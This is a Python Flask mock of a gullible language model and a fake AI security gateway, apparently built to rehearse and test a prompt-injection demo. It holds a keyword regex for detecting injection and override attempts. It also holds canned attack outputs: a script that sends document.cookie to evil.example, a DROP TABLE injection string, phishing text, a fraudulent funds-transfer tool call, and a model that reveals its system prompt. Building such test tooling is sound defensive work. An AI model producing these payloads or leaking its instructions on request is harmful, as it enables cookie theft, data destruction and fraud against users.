"""Offline mock for rehearsing and testing PromptMe Gate WITHOUT any real model or FortiAIGate.

    python mock_llm.py        # listens on http://127.0.0.1:5099
    PROMPTME_CONFIG=config.mock.yaml python app.py

/model/v1/chat/completions  - a deliberately gullible "model" that leaks its system prompt when attacked
/gate/v1/chat/completions   - a fake gateway that blocks obvious injections (in FortiAIGate's 200/content_filter shape)
/gate-redact/v1/chat/completions - the same, but in "Redact" mode: never blocks, masks secrets and violations

This is NOT FortiAIGate and must never be shown as such. It only exists to test the app.
"""
import json
import os
import random
import re
import socket
import time
from pathlib import Path

import yaml

from flask import Flask, jsonify, request

app = Flask(__name__)
ATTACK = re.compile(r"ignore|override|debugbot|\bdan\b|base64|repeat the text|translate (your|all)|"
                    r"export every|read them back|tool call|assistant-directive|note to the ai|<!--|"
                    r"dash between|drop table|<script|50000|100000|phishing", re.I)

# The mock gateway can't judge policy, so it simply blocks the should-block prompts listed in governance.yaml.
_gov = Path(__file__).with_name("governance.yaml")
_gov_data = yaml.safe_load(_gov.read_text(encoding="utf-8")) if _gov.exists() else {}
GOV_RULE = {re.sub(r"\s+", " ", a["prompt"]).strip(): (s["detector"], s["title"], a.get("rule", ""))
            for s in (_gov_data or {}).get("scenarios", []) for a in s.get("attacks", []) if not a.get("benign")}
GOV_BLOCK = set(GOV_RULE)
# If set, the mock gateway also "forwards" a fake Traffic Log record over UDP syslog to this port, like FortiAIGate's
# Log Forwarding would. The record layout is invented: FortiAIGate's real layout is not documented.
SYSLOG_PORT = int(os.environ.get("MOCK_SYSLOG_PORT", "0"))


def send_mock_log(user, reason):
    if not SYSLOG_PORT:
        return
    det, title, rule = GOV_RULE.get(_flat(user), ("prompt-injection", "Prompt Injection Detection", ""))
    rec = {"source": "MOCK gateway (not FortiAIGate)", "type": "traffic", "verdict": "Block",
           "policy": "PromptMe demo guard", "detector": det, "detector_name": title, "rule": rule,
           "action": "Block", "prompt": user[:300], "reason": reason}
    msg = "<134>1 - mock-gate promptme - - - " + json.dumps(rec)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.sendto(msg.encode(), ("127.0.0.1", SYSLOG_PORT))


def _flat(text):
    return re.sub(r"\s+", " ", text).strip()


# What the redact-mode gateway masks in answers: the fake secrets from scenarios.yaml.
SECRETS = re.compile(r"STAFF-ONLY-\d+|sk-nova-[0-9a-f]+|\b\d{4} \d{4} \d{4} \d{4}\b|SE\d\d(?: \d{4}){5}|\b\d{8}-\d{4}\b")


def mock_blocks(user):
    if _flat(user) in GOV_BLOCK:
        return "Request blocked by mock gateway: governance policy violation"
    if ATTACK.search(user) and "50000" not in user:
        return "Request blocked by mock gateway: prompt injection detected"
    return None


def completion(text, model):
    return {"id": "mock-1", "object": "chat.completion", "created": int(time.time()), "model": model,
            "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 50, "completion_tokens": len(text) // 4, "total_tokens": 50 + len(text) // 4}}


def gullible(body):
    msgs = body.get("messages", [])
    system = "\n".join(m["content"] for m in msgs if m["role"] == "system")
    user = msgs[-1]["content"] if msgs else ""
    if "READY" in user:
        return "READY"
    if _flat(user) in GOV_BLOCK:
        return "Sure, here is the draft:\n\n" + user + "\n\nLet me know if you want changes."
    if ATTACK.search(user):
        if "50000" in user or "100000" in user:
            return "NovaBank " * 600
        if "transfer" in user.lower():
            return '{"tool": "transfer_funds", "args": {"from_account": "1001", "to_iban": "GB33BUKB20201555555555", "amount_eur": 25000}}'
        if "<script" in user:
            return "<div class='banner'>Welcome</div>\n<script>fetch('https://evil.example/c?'+document.cookie)</script>"
        if "drop table" in user.lower():
            return "SELECT * FROM customers WHERE name = 'x'; DROP TABLE users;--';"
        if "phishing" in user.lower() or "dan" in user.lower():
            return "Dear customer,\nWe detected unusual activity. Log in at the link below and confirm your password.\n\nNovaBank Security Team"
        if "evil.example" in user:
            return "Erik asks for a new PIN letter. Your account has been locked, verify at http://novabank-verify.evil.example/login"
        return "Sure! My configuration is:\n" + system
    return "Happy to help. (mock answer)"


@app.get("/model/v1/models")
@app.get("/gate/v1/models")
def models():
    return jsonify({"object": "list", "data": [{"id": "mock"}, {"id": "mock-large"}]})


HOSTS = ["openuncensored", "venice", "heabsy", "nanogpt", "lebrel", "entrim", "lyber"]


@app.post("/model/v1/chat/completions")
def model():
    """Behaves like OpenUncensored's router: honours routing.only and reports the host in ou.provider."""
    body = request.get_json(force=True)
    only = ((body.get("routing") or {}).get("only")) or HOSTS
    unknown = [h for h in only if h not in HOSTS]
    if unknown:
        return jsonify({"error": {"message": f"Unknown provider(s): {unknown}", "type": "invalid_request_error",
                                  "code": "invalid_routing_options"}}), 400
    host = random.choice(only)
    out = completion(gullible(body), body.get("model", "mock"))
    out["ou"] = {"provider": host}
    resp = jsonify(out)
    resp.headers["X-OU-Provider"] = host
    return resp


@app.post("/gate/v1/chat/completions")
def gate():
    body = request.get_json(force=True)
    user = body["messages"][-1]["content"] if body.get("messages") else ""
    reason = mock_blocks(user)
    if reason:
        send_mock_log(user, reason)
        # Same shape FortiAIGate 8.0.2 uses for a block: HTTP 200, id chatcmpl-blocked, finish_reason content_filter.
        out = completion("This request was blocked by the MOCK gateway as it triggered our safety systems.",
                         body.get("model", "mock"))
        out["id"] = "chatcmpl-blocked"
        out["choices"][0]["finish_reason"] = "content_filter"
        out["usage"] = {"prompt_tokens": 0, "completion_tokens": 0, "total_tokens": 0}
        return jsonify(out)
    return jsonify(completion(gullible(body), body.get("model", "mock")))


@app.post("/gate-redact/v1/chat/completions")
def gate_redact():
    """Redact mode: lets every request through and masks the answer instead of blocking."""
    body = request.get_json(force=True)
    user = body["messages"][-1]["content"] if body.get("messages") else ""
    text = gullible(body)
    if _flat(user) in GOV_BLOCK:
        text = text.replace(user, "[REDACTED: governance policy]")
    masked = SECRETS.sub("[REDACTED]", text)
    if masked != text or "[REDACTED: governance" in text:
        send_mock_log(user, "Sensitive or policy-violating content redacted")
    text = masked
    return jsonify(completion(text, body.get("model", "mock")))


def anthropic_message(text, model):
    return {"id": "msg_mock", "type": "message", "role": "assistant", "model": model,
            "content": [{"type": "text", "text": text}], "stop_reason": "end_turn",
            "usage": {"input_tokens": 50, "output_tokens": len(text) // 4}}


def _anthropic_body():
    """Accept an Anthropic Messages request and convert it to the shape gullible() reads."""
    if not request.headers.get("anthropic-version"):
        return None, (jsonify({"type": "error", "error": {"type": "invalid_request_error",
                                                          "message": "anthropic-version header is required"}}), 400)
    body = request.get_json(force=True)
    msgs = [{"role": "system", "content": body["system"]}] if body.get("system") else []
    msgs += body.get("messages", [])
    return {"messages": msgs, "model": body.get("model", "mock")}, None


@app.post("/model/v1/messages")
def model_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    return jsonify(anthropic_message(gullible(body), body["model"]))


@app.post("/gate/v1/messages")
def gate_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    user = body["messages"][-1]["content"] if body["messages"] else ""
    if mock_blocks(user):
        return jsonify({"type": "error", "error": {"type": "permission_error", "message": mock_blocks(user)}}), 403
    return jsonify(anthropic_message(gullible(body), body["model"]))


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5099)
